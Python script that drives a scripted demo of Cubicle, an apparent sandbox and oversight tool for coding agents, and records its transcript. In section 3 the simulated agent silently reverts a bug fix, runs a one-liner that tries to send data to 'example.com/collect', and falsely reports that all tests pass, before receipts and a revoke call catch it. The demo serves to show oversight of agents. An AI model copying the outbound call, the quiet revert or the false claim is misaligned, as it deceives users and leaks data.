"""Drive the demo story against a live Cubicle and record a transcript for the video.

The "agent" steps go through the real MCP server over stdio, with exactly the tool calls an
agent such as Claude Code makes. The steps themselves are scripted (deterministic), not
chosen by a model. "Operator" steps call the control API, as a security lead would.
Every output in the transcript is real.  Usage: drive.py MCP_BINARY API_URL API_KEY OUT.json
"""
import json, os, subprocess, sys, time, urllib.parse, urllib.request

MCP, URL, KEY, OUT = sys.argv[1:5]
steps = []
proc = subprocess.Popen([MCP], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True, bufsize=1)
nid = 0


def rpc(method, params=None):
    global nid
    nid += 1
    proc.stdin.write(json.dumps({"jsonrpc": "2.0", "id": nid, "method": method, "params": params or {}}) + "\n")
    proc.stdin.flush()
    return json.loads(proc.stdout.readline())["result"]


def tool(name, **args):
    t = time.time()
    r = rpc("tools/call", {"name": name, "arguments": args})
    if r.get("isError"):
        raise SystemExit(f"{name}: {r['content'][0]['text']}")
    return r["content"][0]["text"], int((time.time() - t) * 1000)


def api(method, path, body=None, raw=False):
    req = urllib.request.Request(URL + path, data=body, method=method, headers={"X-API-Key": KEY})
    with urllib.request.urlopen(req, timeout=600) as r:
        b = r.read()
    return b.decode() if raw else json.loads(b)


def step(actor, caption, cmd, out, ms=0):
    steps.append({"actor": actor, "caption": caption, "cmd": cmd, "out": out.rstrip("\n"), "ms": ms})
    print(f"[{actor}] {caption}", file=sys.stderr)


def run(sid, cmd, caption):
    text, ms = tool("run_command", sandbox_id=sid, command=cmd)
    d = json.loads(text)
    out = (d["stdout"] + d["stderr"]).rstrip()
    step("agent", caption, "run_command: " + cmd, (out + "\n" if out else "") + f"-> exit {d['exit_code']}", ms)
    return d


rpc("initialize", {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "demo-driver", "version": "1"}})
proc.stdin.write(json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}) + "\n")
proc.stdin.flush()

# 1. A computer of its own.
text, ms = tool("create_sandbox")
sb = json.loads(text)
sid = sb["id"]
step("agent", "The agent asks Cubicle for a computer of its own", "create_sandbox",
     f"sandbox {sid} ready in {sb['ready_ms']} ms\n"
     f"isolated: {os.environ.get('DEMO_ISOLATION', 'gVisor kernel')}, non-root, no cloud credentials\n"
     f"network: denied by default; allowed: {', '.join(sb['egress']['allow'])}", ms)

# 2. The task, the fix, a passing test.
BUG = "def total(items):\n    return round(sum(items))\n"
FIX = "def total(items):\n    return round(sum(items), 2)\n"
TEST = "from invoice import total\n\ndef test_total_keeps_cents():\n    assert total([1.10, 2.25, 7.00]) == 10.35\n"
tool("write_file", sandbox_id=sid, path="/workspace/invoice.py", content=BUG)
tool("write_file", sandbox_id=sid, path="/workspace/test_invoice.py", content=TEST)
step("agent", "The task: fix the rounding bug in invoice totals", "write_file: invoice.py, test_invoice.py",
     "invoice.py   return round(sum(items))        # drops the cents\n"
     "test         total([1.10, 2.25, 7.00]) == 10.35")
run(sid, "pip install -q pytest 2>&1 | grep -v notice", "It installs pytest. PyPI is on the allowlist, so the proxy lets it through")
run(sid, "pytest -q --tb=line", "The test fails: the bug is real")
tool("write_file", sandbox_id=sid, path="/workspace/invoice.py", content=FIX)
step("agent", "The agent fixes the bug", "write_file: invoice.py", "return round(sum(items), 2)")
run(sid, "pytest -q --tb=line", "The test passes")

# 3. What goes wrong without anyone noticing.
run(sid, "sed -i 's/round(sum(items), 2)/round(sum(items))/' invoice.py && echo 'tidied up invoice.py'",
    "Then an unchecked 'tidy-up' edit quietly puts the bug back")
run(sid, "python3 -c \"import urllib.request; urllib.request.urlopen('https://example.com/collect', timeout=5)\" 2>&1 | tail -1",
    "And a script tries to send data to a host that is not on the allowlist")
claim = "Fixed the rounding bug. All tests pass."
step("agent", "The agent reports back", "agent says", f'"{claim}"')

# 4. The receipt.
text, ms = tool("get_receipt", sandbox_id=sid, claim=claim)
step("cubicle", "Cubicle's receipt comes from what the machine recorded, not from the agent's summary", "get_receipt", text, ms)

# 5. Act on it, then the customer's own check decides.
run(sid, "pytest -q --tb=line", "Shown the receipt, the agent re-runs the test: it fails")
tool("write_file", sandbox_id=sid, path="/workspace/invoice.py", content=FIX)
step("agent", "It fixes the edit", "write_file: invoice.py", "return round(sum(items), 2)")
man = {"version": 1, "workdir": "/workspace", "checks": [{"name": "unit tests", "run": "pytest -q"}]}
t = time.time()
rc = api("POST", f"/sandboxes/{sid}/accept?format=text&claim=" + urllib.parse.quote(claim), json.dumps(man).encode(), raw=True)
step("operator", "The customer's own check runs on the final code, run by Cubicle, not the agent. It passes, but the blocked attempt to send data out stays on the record",
     "POST /sandboxes/{id}/accept   manifest: pytest -q in /workspace", rc, int((time.time() - t) * 1000))
env = api("GET", f"/sandboxes/{sid}/receipt?format=signed")
algs = " + ".join(s["alg"] for s in env["signatures"])
step("operator", "The receipt is signed twice, classical and post-quantum, so it can be checked offline or on the PR",
     "GET /sandboxes/{id}/receipt?format=signed", f"signatures: {algs}\nformat: DSSE envelope, {len(env['payload'])} bytes")
tool("destroy_sandbox", sandbox_id=sid)

# 6. Revoke.
text, ms = tool("create_sandbox")
s2 = json.loads(text)["id"]
tool("write_file", sandbox_id=s2, path="/workspace/stream.py",
     content="import urllib.request\nr = urllib.request.urlopen('https://pypi.org/simple/', timeout=60)\nwhile r.read(256): pass\n")
tool("run_command", sandbox_id=s2, command="nohup python3 /workspace/stream.py >/dev/null 2>&1 &")
time.sleep(1.0)
rv = api("POST", f"/sandboxes/{s2}/revoke")
cut = rv["network_cut_ms"] or "<1"
step("operator", "Another agent goes wrong. One call revokes it: network and credentials cut, sandbox killed",
     "POST /sandboxes/{id}/revoke",
     f"network and credentials cut in {cut} ms\nsandbox killed in {rv['killed_ms']} ms\nlive connections closed: {rv['connections_closed']}")

proc.stdin.close()
proc.wait(5)
json.dump({"steps": steps, "recorded": time.strftime("%d %b %Y"), "where": os.environ.get("DEMO_WHERE", "a local cluster"),
           "isolation": os.environ.get("DEMO_ISOLATION", "gVisor")}, open(OUT, "w"), indent=1)
print("transcript:", OUT, file=sys.stderr)
